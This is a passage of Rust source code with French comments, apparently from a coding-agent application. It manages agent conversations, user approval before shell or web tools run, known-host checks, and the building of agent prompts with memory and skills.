//! Conversations de l'agent : journal, boucle, arrêt (DEC-035, DEC-036).
//! Le fichier `.yaide/conversations/<id>.json` est la seule source de l'historique.

use super::agents::{Agent, Agents};
use super::declencheurs;
use super::mcp::Mcp;
use super::outils::{self, Contexte, Limites};
use super::provider::{self, Appel, Effort, ErreurProvider, Message, Reglage};
use super::reglages::{self, Profil, Reglages};
use super::web;
use crate::config;
use crate::journal::{Journal, Severite};
use crate::workflows::execution;
use serde::{Deserialize, Serialize};
use serde_json::{json, Value};
use std::collections::HashMap;
use std::path::PathBuf;
use std::sync::{Arc, Mutex, MutexGuard};
use std::time::{SystemTime, UNIX_EPOCH};
use tokio::task::AbortHandle;

#[derive(Serialize, Deserialize, Clone, Debug, PartialEq)]
#[serde(tag = "type", rename_all = "camelCase")]
pub enum Entree {
    Utilisateur {
        texte: String,
    },
    Agent {
        texte: String,
        #[serde(default, skip_serializing_if = "Option::is_none")]
        auteur: Option<String>,
        #[serde(default, skip_serializing_if = "String::is_empty")]
        raisonnement: String,
        #[serde(default, skip_serializing_if = "Vec::is_empty")]
        blocs: Vec<Value>,
    },
    Outil {
        id: String,
        nom: String,
        arguments: Value,
        argument: String,
        etat: String,
        resultat: String,
        #[serde(default, skip_serializing_if = "Option::is_none")]
        auteur: Option<String>,
        /// Serveur MCP et outil d'origine d'un appel `mcp__…` (REQ-095).
        #[serde(default, skip_serializing_if = "Option::is_none")]
        serveur: Option<String>,
        #[serde(default, skip_serializing_if = "Option::is_none")]
        outil: Option<String>,
        /// Étapes du sous-agent d'un appel `subagent` (REQ-100) ; jamais envoyées au modèle.
        #[serde(default, skip_serializing_if = "Option::is_none")]
        etapes: Option<Vec<Entree>>,
    },
    Fin {
        texte: String,
        #[serde(default, skip_serializing_if = "Option::is_none")]
        auteur: Option<String>,
    },
    Message {
        variante: String,
        texte: String,
        #[serde(default)]
        detail: String,
    },
}

#[derive(Serialize, Deserialize, Clone, Debug)]
#[serde(rename_all = "camelCase")]
pub struct Conversation {
    pub id: String,
    pub titre: String,
    pub profil: String,
    pub cree: u64,
    pub maj: u64,
    pub en_cours: bool,
    pub instructions: String,
    pub tokens: u64,
    pub entrees: Vec<Entree>,
    /// Copie des agents au premier message (DEC-045) ; vide sans agent personnalisé.
    #[serde(default)]
    pub agents: Vec<AgentConv>,
    /// Le dossier de l'agent dont c'est le tour.
    #[serde(default)]
    pub actif: Option<String>,
    /// Le premier message vient d'un déclencheur ou d'un workflow : ses adresses ne rendent
    /// aucun hôte connu (REQ-291).
    #[serde(default)]
    pub declenchee: bool,
    /// Appels demandés par le provider et pas encore commencés ; jamais écrits.
    #[serde(skip)]
    restants: Vec<(Appel, Option<String>, Option<String>)>,
    /// Étape de requête en cours (REQ-085) ; jamais écrite.
    #[serde(skip)]
    etape: Option<Etape>,
    /// Question en attente de la réponse de l'utilisateur (REQ-291) ; jamais écrite.
    #[serde(skip)]
    demande: Option<Demande>,
}

/// Une autorisation demandée avant `bash`, `save_mcp_server`, `save_provider` ou `webfetch`
/// (REQ-291, DEC-182, DEC-192).
#[derive(Clone, Debug)]
struct Demande {
    /// Tiré par Yaide : l'identifiant de l'appel vient du provider et peut se répéter.
    id: String,
    appel: String,
    /// Nom de l'agent personnalisé, s'il y en a un.
    agent: Option<String>,
    sous_agent: bool,
    outil: String,
    /// La commande ou l'adresse entière, ou les arguments de l'autre outil en JSON indenté.
    commande: String,
    /// L'hôte que joindrait `webfetch` ; aucun pour les autres outils.
    site: Option<String>,
    reponse: Arc<Mutex<Option<tokio::sync::oneshot::Sender<bool>>>>,
}

/// Un appel `webfetch` ou `websearch` fini, en échec ou non, dans les entrées ou leurs étapes.
/// Un appel en cours ne compte pas : c'est celui qui pose la question.
fn a_lu_le_web(entrees: &[Entree]) -> bool {
    entrees.iter().any(|e| match e {
        Entree::Outil {
            nom, etat, etapes, ..
        } => {
            (etat != "enCours" && (nom == "webfetch" || nom == "websearch"))
                || etapes.as_deref().is_some_and(a_lu_le_web)
        }
        _ => false,
    })
}

/// Un `websearch` réussi des entrées ou de leurs étapes a un résultat à un hôte que `est_lui`
/// reconnaît.
fn trouve_par_recherche(entrees: &[Entree], est_lui: &dyn Fn(String) -> bool) -> bool {
    entrees.iter().any(|e| match e {
        Entree::Outil {
            nom,
            etat,
            resultat,
            etapes,
            ..
        } => {
            (nom == "websearch"
                && etat == "reussi"
                && web::hotes_des_resultats(resultat).any(est_lui))
                || etapes
                    .as_deref()
                    .is_some_and(|x| trouve_par_recherche(x, est_lui))
        }
        _ => false,
    })
}

/// Hôte écrit dans un message de l'utilisateur ou trouvé par une recherche (DEC-192). `journal` :
/// celui du sous-agent ; ses messages, comme ceux des étapes, sont des consignes du modèle.
fn hote_connu(hote: &str, conv: Option<&Mutex<Conversation>>, journal: &[Entree]) -> bool {
    let est_lui = |h: String| web::sans_www(&h) == web::sans_www(hote);
    trouve_par_recherche(journal, &est_lui)
        || conv.is_some_and(|c| {
            let c = verrou(c);
            let messages = c.entrees.iter().filter_map(|e| match e {
                Entree::Utilisateur { texte } => Some(texte),
                _ => None,
            });
            messages
                .skip(usize::from(c.declenchee))
                .flat_map(|t| web::hotes_du_texte(t))
                .any(est_lui)
                || trouve_par_recherche(&c.entrees, &est_lui)
        })
}

/// Ce que le provider est en train d'envoyer, relu par la route (REQ-085).
#[derive(Clone, Debug)]
struct Etape {
    /// `attend`, `raisonne` ou `repond`.
    phase: &'static str,
    provider: &'static str,
    auteur: Option<String>,
    raisonnement: String,
    /// Index que prendra l'entrée de l'étape dans le journal.
    rang: usize,
    /// Pour un sous-agent : l'`id` de l'appel `subagent` et le rang de l'étape dans ses `etapes`.
    sous_agent: Option<(String, usize)>,
}

#[derive(Serialize, Deserialize, Clone, Debug)]
#[serde(rename_all = "camelCase")]
pub struct AgentConv {
    pub dossier: String,
    pub nom: String,
    pub avatar: String,
    pub couleur: String,
    #[serde(default)]
    pub profil: Option<String>,
    pub instructions: String,
    #[serde(default)]
    pub tokens: u64,
}

/// Envoi refusé avant toute écriture et toute requête.
#[derive(Debug, PartialEq)]
pub struct Refus {
    pub motif: &'static str,
    pub provider: Option<&'static str>,
}

#[derive(Debug, PartialEq)]
pub enum ErreurEnvoi {
    Refus(Refus),
    /// Conversation inconnue.
    Inconnue,
    Systeme(String),
}

struct Tour {
    conv: Arc<Mutex<Conversation>>,
    abort: AbortHandle,
}

pub struct Gestionnaire {
    dossier: PathBuf,
    projet: PathBuf,
    reglages: Arc<Reglages>,
    agents: Arc<Agents>,
    client: reqwest::Client,
    limites: Limites,
    registre: Mutex<HashMap<String, Tour>>,
    /// Les serveurs MCP de l'instance, partagés par toutes les conversations (REQ-095).
    mcp: Mcp,
    /// État des déclencheurs des agents (REQ-164).
    declencheurs: Mutex<declencheurs::Etat>,
    /// Journal des tours déclenchés (REQ-173) et, par conversation, le tour déclenché
    /// qui n'a pas fini : (agent, évènement).
    journal: Mutex<declencheurs::Journal>,
    /// Journal des logs de Yaide (REQ-186).
    logs: Arc<Journal>,
    /// Les serveurs de langage de l'instance, partagés avec les pages (REQ-237, DEC-142).
    lsp: Arc<crate::lsp::processus::Gestionnaire>,
    declenches: Mutex<HashMap<String, (String, String)>>,
    /// L'état des exécutions de workflows et le gestionnaire lui-même, pour `run_workflow`
    /// (REQ-196) ; branchés par le serveur.
    workflows: std::sync::OnceLock<(Arc<Mutex<execution::Etat>>, std::sync::Weak<Gestionnaire>)>,
}

fn maintenant() -> u64 {
    SystemTime::now()
        .duration_since(UNIX_EPOCH)
        .map_or(0, |d| d.as_millis() as u64)
}

fn verrou<T>(m: &Mutex<T>) -> MutexGuard<'_, T> {
    m.lock().unwrap_or_else(|e| e.into_inner())
}

fn id_valide(id: &str) -> bool {
    !id.is_empty()
        && id.len() <= 64
        && id
            .chars()
            .all(|c| c.is_ascii_alphanumeric() || c == '-' || c == '_')
}

fn nouvel_id() -> Result<String, String> {
    use ring::rand::{SecureRandom, SystemRandom};
    let mut o = [0u8; 8];
    SystemRandom::new()
        .fill(&mut o)
        .map_err(|_| "tirage aléatoire impossible".to_string())?;
    Ok(o.iter().map(|b| format!("{b:02x}")).collect())
}

/// La première ligne du message, 50 caractères au plus.
pub fn titre(texte: &str) -> String {
    let ligne = texte
        .lines()
        .map(str::trim)
        .find(|l| !l.is_empty())
        .unwrap_or("");
    if ligne.chars().count() > 50 {
        let mut t: String = ligne.chars().take(50).collect();
        t.push('…');
        t
    } else {
        ligne.to_string()
    }
}

/// Les messages du provider d'une conversation sans agent personnalisé.
fn messages(entrees: &[Entree]) -> Vec<Message> {
    messages_pour(entrees, None, &[], &[])
}

/// Réunit les messages consécutifs de l'utilisateur seulement avec des agents (`reunir`).
fn ajouter_utilisateur(sortie: &mut Vec<Message>, texte: String, reunir: bool) {
    match sortie.last_mut() {
        Some(Message::Utilisateur(precedent)) if reunir => {
            precedent.push_str("\n\n");
            precedent.push_str(&texte);
        }
        _ => sortie.push(Message::Utilisateur(texte)),
    }
}

/// Les messages du provider pour l'agent `moi` (`None` : sans agent), déduits du journal :
/// `fin` et `message` ne partent pas. Les réponses des autres agents partent en message de
/// l'utilisateur précédé de leur nom (`noms` : dossier, nom) ; leurs appels ne partent pas.
/// Un message dont le premier mot est `/<skill>` d'un des `skills` de `moi` (dossiers) reçoit la
/// ligne d'invocation (REQ-258).
fn messages_pour(
    entrees: &[Entree],
    moi: Option<&str>,
    noms: &[(String, String)],
    skills: &[String],
) -> Vec<Message> {
    let mien = |auteur: &Option<String>| auteur.as_deref() == moi;
    let mut sortie = Vec::new();
    let mut i = 0;
    while i < entrees.len() {
        match &entrees[i] {
            Entree::Utilisateur { texte } => {
                let mut texte = texte.clone();
                let premier = texte.split_whitespace().next().unwrap_or("");
                if let (Some(d), Some(skill)) = (moi, premier.strip_prefix('/')) {
                    if texte.starts_with('/') && skills.iter().any(|s| s == skill) {
                        texte.push_str(&format!(
                            "\n\nThe user invokes your skill {skill}: read .yaide/agents/{d}/skills/{skill}/SKILL.md and follow it for this message."
                        ));
                    }
                }
                ajouter_utilisateur(&mut sortie, texte, moi.is_some());
                i += 1;
            }
            Entree::Agent { texte, auteur, .. } if !mien(auteur) => {
                if !texte.is_empty() {
                    let d = auteur.as_deref().unwrap_or("");
                    let nom = noms.iter().find(|(x, _)| x == d).map_or(d, |(_, n)| n);
                    ajouter_utilisateur(&mut sortie, format!("[{nom}] {texte}"), moi.is_some());
                }
                i += 1;
            }
            Entree::Outil { auteur, .. } if !mien(auteur) => i += 1,
            Entree::Agent { .. } | Entree::Outil { .. } => {
                let (texte, blocs) = match &entrees[i] {
                    Entree::Agent { texte, blocs, .. } => {
                        i += 1;
                        (texte.clone(), blocs.clone())
                    }
                    _ => (String::new(), Vec::new()),
                };
                let mut appels = Vec::new();
                let mut resultats = Vec::new();
                while let Some(Entree::Outil {
                    id,
                    nom,
                    arguments,
                    etat,
                    resultat,
                    auteur,
                    ..
                }) = entrees.get(i)
                {
                    if !mien(auteur) {
                        break;
                    }
                    appels.push(Appel {
                        id: id.clone(),
                        nom: nom.clone(),
                        arguments: arguments.clone(),
                    });
                    resultats.push(Message::Resultat {
                        id: id.clone(),
                        contenu: resultat.clone(),
                        echec: etat != "reussi",
                    });
                    i += 1;
                }
                if !texte.is_empty() || !appels.is_empty() || !blocs.is_empty() {
                    sortie.push(Message::Agent {
                        texte,
                        appels,
                        blocs,
                    });
                }
                sortie.extend(resultats);
            }
            Entree::Fin { .. } | Entree::Message { .. } => i += 1,
        }
    }
    sortie
}

/// Remet le journal en ordre après un arrêt : chaque appel a un résultat, puis `fin` ou l'alerte.
fn ranger(c: &mut Conversation, yaide_arrete: bool) {
    let auteur = c.actif.take();
    c.etape = None;
    c.demande = None;
    for e in &mut c.entrees {
        if let Entree::Outil {
            etat,
            resultat,
            etapes,
            ..
        } = e
        {
            for etape in etapes.iter_mut().flatten() {
                if let Entree::Outil { etat, resultat, .. } = etape {
                    if etat == "enCours" {
                        *etat = "echec".into();
                        *resultat = "Stopped by the user.".into();
                    }
                }
            }
            if etat == "enCours" {
                *etat = "echec".into();
                *resultat = "Stopped by the user.".into();
            }
        }
    }
    for (a, serveur, outil) in std::mem::take(&mut c.restants) {
        c.entrees.push(Entree::Outil {
            argument: outils::argument_principal(&a.nom, &a.arguments),
            id: a.id,
            nom: a.nom,
            arguments: a.arguments,
            etat: "echec".into(),
            resultat: "Not run: stopped by the user.".into(),
            auteur: auteur.clone(),
            serveur,
            outil,
            etapes: None,
        });
    }
    c.entrees.push(if yaide_arrete {
        Entree::Message {
            variante: "alerte".into(),
            texte: "Interrompu : Yaide a été arrêté.".into(),
            detail: String::new(),
        }
    } else {
        Entree::Fin {
            texte: "Arrêté.".into(),
            auteur,
        }
    });
    c.en_cours = false;
}

fn message_erreur(texte: String, detail: String) -> Entree {
    Entree::Message {
        variante: "erreur".into(),
        texte,
        detail,
    }
}

/// `name:` et `description:` de l'en-tête `---` d'un `SKILL.md`, lus ligne à ligne (REQ-255).
fn entete_skill(texte: &str) -> (Option<String>, Option<String>) {
    let mut lignes = texte.lines();
    if lignes.next().map(str::trim) != Some("---") {
        return (None, None);
    }
    let (mut nom, mut description) = (None, None);
    for l in lignes {
        if l.trim() == "---" {
            break;
        }
        let valeur = |cle: &str| {
            l.strip_prefix(cle)
                .map(|v| v.trim().to_string())
                .filter(|v| !v.is_empty())
        };
        nom = nom.or_else(|| valeur("name:"));
        description = description.or_else(|| valeur("description:"));
    }
    (nom, description)
}

impl Gestionnaire {
    /// Un fournisseur TLS rustls doit déjà être installé.
    pub fn new(
        projet: PathBuf,
        reglages: Arc<Reglages>,
        agents: Arc<Agents>,
        limites: Limites,
    ) -> Self {
        let lsp = crate::lsp::processus::Gestionnaire::new(
            Arc::default(),
            reglages.dossier().to_path_buf(),
        );
        Gestionnaire {
            dossier: projet.join(".yaide").join("conversations"),
            mcp: Mcp::new(projet.clone(), reglages.dossier().join("mcp.json")),
            projet,
            reglages,
            agents,
            client: provider::client(),
            limites,
            registre: Mutex::new(HashMap::new()),
            declencheurs: Mutex::new(declencheurs::Etat::default()),
            journal: Mutex::new(declencheurs::Journal::default()),
            logs: Arc::default(),
            lsp: Arc::new(lsp),
            declenches: Mutex::new(HashMap::new()),
            workflows: std::sync::OnceLock::new(),
        }
    }

    /// Branche les serveurs de langage de l'instance (REQ-237), avant le partage du gestionnaire.
    pub fn avec_lsp(mut self, lsp: Arc<crate::lsp::processus::Gestionnaire>) -> Self {
        self.lsp = lsp;
        self
    }

    /// Branche l'outil `run_workflow` (REQ-196) sur l'état des exécutions du serveur.
    pub fn brancher_workflows(self: &Arc<Self>, etat: Arc<Mutex<execution::Etat>>) {
        let _ = self.workflows.set((etat, Arc::downgrade(self)));
    }

    /// Outil `run_workflow` (REQ-196).
    pub fn lancer_workflow(&self, arguments: &Value) -> outils::Resultat {
        match self
            .workflows
            .get()
            .and_then(|(e, g)| Some((e, g.upgrade()?)))
        {
            Some((etat, moi)) => execution::lancer_par_agent(etat, &moi, arguments),
            None => outils::Resultat {
                contenu: "Les workflows sont désactivés.".into(),
                echec: true,
            },
        }
    }

    /// Journal des logs de Yaide (REQ-186).
    pub fn logs(&self) -> &Arc<Journal> {
        &self.logs
    }

    /// Branche le journal des logs de Yaide (REQ-186), avant le partage du gestionnaire.
    pub fn avec_journal(mut self, logs: Arc<Journal>) -> Self {
        self.mcp = self.mcp.avec_journal(logs.clone());
        self.logs = logs;
        self
    }

    fn fichier(&self, id: &str) -> PathBuf {
        self.dossier.join(format!("{id}.json"))
    }

    fn sauver(&self, c: &Conversation) -> Result<(), String> {
        let octets = serde_json::to_vec_pretty(c).map_err(|e| e.to_string())?;
        config::ecrire_atomique(&self.fichier(&c.id), &octets)
    }

    fn sauver_ou_dire(&self, c: &Conversation) {
        if let Err(e) = self.sauver(c) {
            eprintln!("conversation {} : {e}", c.id);
            self.logs.ecrire(
                Severite::Erreur,
                &format!("La conversation {} n'a pas été enregistrée : {e}.", c.id),
            );
        }
    }

    fn charger(&self, id: &str) -> Option<Conversation> {
        if !id_valide(id) {
            return None;
        }
        serde_json::from_slice(&std::fs::read(self.fichier(id)).ok()?).ok()
    }

    /// Change le journal pendant un tour et l'écrit. Faux si le tour a été arrêté entre-temps.
    fn modifier(&self, conv: &Mutex<Conversation>, f: impl FnOnce(&mut Conversation)) -> bool {
        let mut c = verrou(conv);
        if !c.en_cours {
            return false;
        }
        f(&mut c);
        c.maj = maintenant();
        self.sauver_ou_dire(&c);
        true
    }

    fn profil(&self, id: &str) -> Option<Profil> {
        let vue = self.reglages.vue();
        let profils = vue.get("profils")?.as_array()?.clone();
        profils
            .into_iter()
            .filter_map(|p| serde_json::from_value::<Profil>(p).ok())
            .find(|p| p.id == id)
    }

    fn lignes_fixes(&self) -> String {
        format!(
            "You are a coding agent working in the project located at {}. \
Use your tools (read, write, edit, bash, glob, grep, websearch, webfetch, lsp_diagnostics, lsp_definition, lsp_implementation, lsp_references, lsp_hover, lsp_symbols, lsp_rename, lsp_code_actions, lsp_format) to inspect and change the project. \
Always give file paths relative to the project root. \
To search text in the project, prefer grep to bash. \
To navigate and refactor code (diagnostics, definitions, implementations, references, hover, symbols, renaming, code actions, formatting), prefer the lsp_* tools to bash and to manual edits.",
            self.projet.display()
        )
    }

    /// Texte d'un fichier s'il existe, se lit en texte et n'est pas vide.
    fn lire_texte(chemin: PathBuf) -> Option<String> {
        let t = String::from_utf8(std::fs::read(chemin).ok()?).ok()?;
        (!t.trim().is_empty()).then_some(t)
    }

    fn instructions(&self) -> String {
        let mut t = self.lignes_fixes();
        if let Ok(octets) = std::fs::read(self.projet.join("AGENTS.md")) {
            if let Ok(agents) = String::from_utf8(octets) {
                t.push_str("\n\nProject instructions (AGENTS.md):\n");
                t.push_str(&agents);
            }
        }
        t
    }

    /// Instructions d'un agent, écrites une fois (REQ-066) : lignes fixes, son nom et les
    /// autres agents, `AGENTS.md` de la racine, son `PERSONA.md`, son `AGENTS.md`, puis le méta-prompt et sa mémoire
    /// `MEMOIRE.md` (REQ-205).
    fn instructions_agent(&self, agent: &Agent, autres: &[&str]) -> String {
        let mut t = self.lignes_fixes();
        t.push_str(&format!(
            " Your name is {}. You talk with the user",
            agent.nom
        ));
        if autres.is_empty() {
            t.push('.');
        } else {
            t.push_str(&format!(
                " and with the agents {}, who answer in turn. Their messages start with their name in brackets.",
                autres.join(", ")
            ));
        }
        let dossier = self
            .projet
            .join(".yaide")
            .join("agents")
            .join(&agent.dossier);
        let parties = [
            (
                "Project instructions (AGENTS.md)",
                self.projet.join("AGENTS.md"),
            ),
            ("Your persona (PERSONA.md)", dossier.join("PERSONA.md")),
            ("Your instructions (AGENTS.md)", dossier.join("AGENTS.md")),
        ];
        for (titre, chemin) in parties {
            if let Some(texte) = Self::lire_texte(chemin) {
                t.push_str(&format!("\n\n{titre}:\n{texte}"));
            }
        }
        t.push_str(&format!(
            "\n\nYour memory (MEMOIRE.md): .yaide/agents/{}/MEMOIRE.md.\n\
             Keep your memory up to date with your file tools, without being asked: note the key points of a conversation that will be useful later (a decision, a preference of the user, a lasting fact about the project), and whatever the user asks you to remember. One short line per point. Create the file if it does not exist. Keep what is already there, correct what has become wrong, and erase what the user asks you to forget. Never write a secret in it.\n\n",
            agent.dossier
        ));
        match Self::lire_texte(dossier.join("MEMOIRE.md")) {
            Some(m) => t.push_str(&m),
            None => t.push_str("Your memory is empty."),
        }
        t.push_str(&self.skills_agent(&agent.dossier));
        t
    }

    /// Les skills d'un agent (REQ-255, REQ-258) : sous-dossiers de `skills/` qui ont un
    /// `SKILL.md`, par ordre alphabétique, avec `name:` et `description:` de son en-tête.
    /// Relus à chaque appel : (sous-dossier, name, description).
    pub fn skills_de(&self, dossier: &str) -> Vec<(String, Option<String>, Option<String>)> {
        let base = self.projet.join(format!(".yaide/agents/{dossier}/skills"));
        let mut noms: Vec<String> = std::fs::read_dir(&base)
            .into_iter()
            .flatten()
            .flatten()
            .filter(|e| e.path().join("SKILL.md").is_file())
            .filter_map(|e| e.file_name().into_string().ok())
            .collect();
        noms.sort();
        noms.into_iter()
            .map(|d| {
                let texte = Self::lire_texte(base.join(&d).join("SKILL.md")).unwrap_or_default();
                let (nom, description) = entete_skill(&texte);
                (d, nom, description)
            })
            .collect()
    }

    /// Partie des instructions sur les skills de l'agent (REQ-255) : consignes fixes, puis une
    /// ligne par sous-dossier de `skills/` qui a un `SKILL.md`. Seuls `name:` et `description:`
    /// de l'en-tête sont lus ; rien n'est créé sur le disque.
    fn skills_agent(&self, dossier: &str) -> String {
        let rel = format!(".yaide/agents/{dossier}/skills");
        let mut t = format!(
            "\n\nYour skills folder: {rel}/.\n\
             A skill is a subfolder of it that holds a SKILL.md: a header of `---`, `name: <name>`, `description: <one line>`, `---`, then the method. Before a task that one of your skills covers, read its SKILL.md. When you work out a method that can be reused, or when the user asks, create or improve a skill in this folder with your file tools, in this format. Your skills are yours alone: do not use or modify the skills of another agent.\n\n"
        );
        let skills = self.skills_de(dossier);
        if skills.is_empty() {
            t.push_str("You have no skills yet.");
        }
        let lignes: Vec<String> = skills
            .into_iter()
            .map(|(d, nom, description)| {
                format!(
                    "- {}: {} ({rel}/{d}/SKILL.md)",
                    nom.unwrap_or_else(|| d.clone()),
                    description.unwrap_or_else(|| "(no description)".into())
                )
            })
            .collect();
        t.push_str(&lignes.join("\n"));
        t
    }

    /// Profil d'un agent : le sien, sinon le profil par défaut.
    fn profil_agent(&self, id: Option<&str>) -> Option<Profil> {
        if let Some(p) = id.and_then(|i| self.profil(i)) {
            return Some(p);
        }
        let vue = self.reglages.vue();
        let profils: Vec<Profil> = vue
            .get("profils")?
            .as_array()?
            .iter()
            .filter_map(|p| serde_json::from_value(p.clone()).ok())
            .collect();
        let defaut = profils.iter().position(|p| p.defaut).unwrap_or(0);
        profils.into_iter().nth(defaut)
    }

    /// Accepte un message : écrit le journal puis lance le tour. Un refus n'écrit rien.
    pub fn envoyer(
        self: &Arc<Self>,
        conversation: Option<&str>,
        profil: &str,
        texte: &str,
    ) -> Result<String, ErreurEnvoi> {
        self.envoyer_avec(conversation, profil, &[], texte)
    }

    /// Comme `envoyer`, avec des agents personnalisés à la création d'une conversation.
    /// Une conversation qui a des agents garde les siens et ignore `profil` et `agents`.
    pub fn envoyer_avec(
        self: &Arc<Self>,
        conversation: Option<&str>,
        profil: &str,
        agents: &[Agent],
        texte: &str,
    ) -> Result<String, ErreurEnvoi> {
        self.envoyer_marque(conversation, profil, agents, texte, None)
    }

    /// Soumission d'un déclencheur : nouvelle conversation avec l'agent seul, tour marqué
    /// comme déclenché et annoncé au journal (REQ-173).
    pub fn envoyer_declenche(
        self: &Arc<Self>,
        agent: &Agent,
        texte: &str,
    ) -> Result<String, ErreurEnvoi> {
        let marque = (agent.nom.clone(), declencheurs::evenement_court(texte));
        self.envoyer_marque(None, "", std::slice::from_ref(agent), texte, Some(marque))
    }

    /// Ajoute une entrée au journal des tours déclenchés.
    pub fn journaliser(&self, agent: &str, sorte: &str, evenement: &str, phrase: Option<&str>) {
        verrou(&self.journal).ajouter(agent, sorte, evenement, phrase);
        let (severite, texte) = match (sorte, phrase) {
            ("debut", _) => (
                Severite::Information,
                format!("{agent} démarre : {evenement}."),
            ),
            ("fin", _) => (
                Severite::Information,
                format!("{agent} a terminé : {evenement}."),
            ),
            ("erreur", _) => (
                Severite::Erreur,
                format!("{agent} s'est arrêté avant la fin : {evenement}."),
            ),
            (_, p) => (
                Severite::Erreur,
                format!("{agent} n'a pas pu démarrer : {}", p.unwrap_or_default()),
            ),
        };
        self.logs.ecrire(severite, &texte);
    }

    /// Le journal des tours déclenchés après l'entrée `depuis` (REQ-173).
    /// Avec `attentes` (REQ-291) : les demandes d'autorisation en attente des seuls tours
    /// déclenchés (conversation, demande, agent, évènement court, outil). Verrous dans l'ordre
    /// registre, conversation, `declenches`.
    pub fn lire_journal(&self, depuis: Option<u64>) -> Value {
        let mut lu = verrou(&self.journal).lire(depuis);
        let registre = verrou(&self.registre);
        let attentes: Vec<Value> = registre
            .iter()
            .filter_map(|(id, t)| {
                let c = verrou(&t.conv);
                let d = c.demande.as_ref()?;
                let (agent, evenement) = verrou(&self.declenches).get(id)?.clone();
                Some(json!({
                    "conversation": id, "demande": d.id, "agent": agent,
                    "evenement": evenement, "outil": d.outil,
                }))
            })
            .collect();
        lu["attentes"] = Value::Array(attentes);
        lu
    }

    /// Fin d'un tour déclenché : seul celui qui retire la marque écrit la fin.
    fn finir_declenche(&self, id: &str, sorte: &str) {
        if let Some((agent, evenement)) = verrou(&self.declenches).remove(id) {
            self.journaliser(&agent, sorte, &evenement, None);
        }
    }

    fn envoyer_marque(
        self: &Arc<Self>,
        conversation: Option<&str>,
        profil: &str,
        agents: &[Agent],
        texte: &str,
        declenche: Option<(String, String)>,
    ) -> Result<String, ErreurEnvoi> {
        let refus = |motif, provider| Err(ErreurEnvoi::Refus(Refus { motif, provider }));
        let mut registre = verrou(&self.registre);
        let existant = match conversation {
            Some(id) => Some(match registre.get(id) {
                Some(t) => (t.conv.clone(), true),
                None => {
                    let mut c = self.charger(id).ok_or(ErreurEnvoi::Inconnue)?;
                    if c.en_cours {
                        ranger(&mut c, true);
                        self.sauver(&c).map_err(ErreurEnvoi::Systeme)?;
                    }
                    (Arc::new(Mutex::new(c)), false)
                }
            }),
            None => None,
        };
        let equipe: Vec<AgentConv> = match &existant {
            Some((c, _)) => verrou(c).agents.clone(),
            None => {
                let noms: Vec<&str> = agents.iter().map(|a| a.nom.as_str()).collect();
                agents
                    .iter()
                    .map(|a| AgentConv {
                        dossier: a.dossier.clone(),
                        nom: a.nom.clone(),
                        avatar: a.avatar.clone(),
                        couleur: a.couleur.clone(),
                        profil: a.profil.clone(),
                        instructions: self.instructions_agent(
                            a,
                            &noms
                                .iter()
                                .copied()
                                .filter(|n| *n != a.nom)
                                .collect::<Vec<_>>(),
                        ),
                        tokens: 0,
                    })
                    .collect()
            }
        };
        // Profil de la conversation : celui du message, ou celui du premier agent.
        let (profil_conv, nom_en_cours) = if equipe.is_empty() {
            let Some(p) = self.profil(profil) else {
                return refus("sans-profil", None);
            };
            let prov = reglages::provider(&p.provider)
                .ok_or_else(|| ErreurEnvoi::Systeme("provider du profil inconnu".into()))?;
            let nom = Some(prov.nom());
            if prov.cle_obligatoire() && self.reglages.cle(prov.id()).is_none() {
                return refus("sans-cle", nom);
            }
            if let (Some((c, _)), Some(f)) = (&existant, p.fenetre) {
                if verrou(c).tokens >= f {
                    return refus("contexte-plein", nom);
                }
            }
            (p.id, nom)
        } else {
            let mut premier = String::new();
            let mut premier_nom = None;
            for (i, a) in equipe.iter().enumerate() {
                let Some(p) = self.profil_agent(a.profil.as_deref()) else {
                    return refus("sans-profil", None);
                };
                let prov = reglages::provider(&p.provider)
                    .ok_or_else(|| ErreurEnvoi::Systeme("provider du profil inconnu".into()))?;
                let nom = Some(prov.nom());
                if prov.cle_obligatoire() && self.reglages.cle(prov.id()).is_none() {
                    return refus("sans-cle", nom);
                }
                if p.fenetre.is_some_and(|f| a.tokens >= f) {
                    return refus("contexte-plein", nom);
                }
                if i == 0 {
                    premier = p.id;
                    premier_nom = nom;
                }
            }
            (premier, premier_nom)
        };
        if matches!(existant, Some((_, true))) {
            return refus("en-cours", nom_en_cours);
        }
        let conv = match existant {
            Some((c, _)) => {
                {
                    let mut g = verrou(&c);
                    if g.agents.is_empty() {
                        g.profil = profil_conv;
                    }
                    g.en_cours = true;
                    g.maj = maintenant();
                    g.entrees.push(Entree::Utilisateur {
                        texte: texte.to_string(),
                    });
                    self.sauver(&g).map_err(ErreurEnvoi::Systeme)?;
                }
                c
            }
            None => {
                let maj = maintenant();
                let c = Conversation {
                    id: nouvel_id().map_err(ErreurEnvoi::Systeme)?,
                    titre: titre(texte),
                    profil: profil_conv,
                    cree: maj,
                    maj,
                    en_cours: true,
                    instructions: if equipe.is_empty() {
                        self.instructions()
                    } else {
                        String::new()
                    },
                    tokens: 0,
                    entrees: vec![Entree::Utilisateur {
                        texte: texte.to_string(),
                    }],
                    agents: equipe,
                    actif: None,
                    declenchee: declenche.is_some(),
                    restants: Vec::new(),
                    etape: None,
                    demande: None,
                };
                self.sauver(&c).map_err(ErreurEnvoi::Systeme)?;
                Arc::new(Mutex::new(c))
            }
        };
        let id = verrou(&conv).id.clone();
        if let Some((agent, evenement)) = declenche {
            self.journaliser(&agent, "debut", &evenement, None);
            verrou(&self.declenches).insert(id.clone(), (agent, evenement));
        }
        let tache = tokio::spawn(self.clone().tour(conv.clone()));
        registre.insert(
            id.clone(),
            Tour {
                conv,
                abort: tache.abort_handle(),
            },
        );
        Ok(id)
    }

    /// Tour déclenché d'un workflow (REQ-195) : nouvelle conversation avec l'agent seul, puis
    /// attente de la fin du tour. Rend le texte de la dernière réponse de l'agent ; un refus
    /// est enregistré dans une conversation (AC-164-6) et rendu comme erreur.
    pub async fn tour_pour_workflow(
        self: &Arc<Self>,
        agent: &Agent,
        texte: &str,
        mut arret: tokio::sync::watch::Receiver<bool>,
    ) -> Result<String, String> {
        let id = match self.envoyer_declenche(agent, texte) {
            Ok(id) => id,
            Err(ErreurEnvoi::Refus(r)) => {
                let phrase = declencheurs::phrase_de_refus(&r);
                let enregistre = self.enregistrer_refus(agent, texte, &phrase);
                self.journaliser(
                    &agent.nom,
                    "refus",
                    &declencheurs::evenement_court(texte),
                    Some(&phrase),
                );
                enregistre?;
                return Err(phrase);
            }
            Err(ErreurEnvoi::Systeme(m)) => return Err(m),
            Err(ErreurEnvoi::Inconnue) => return Err("conversation inconnue".into()),
        };
        while verrou(&self.registre).contains_key(&id) {
            tokio::select! {
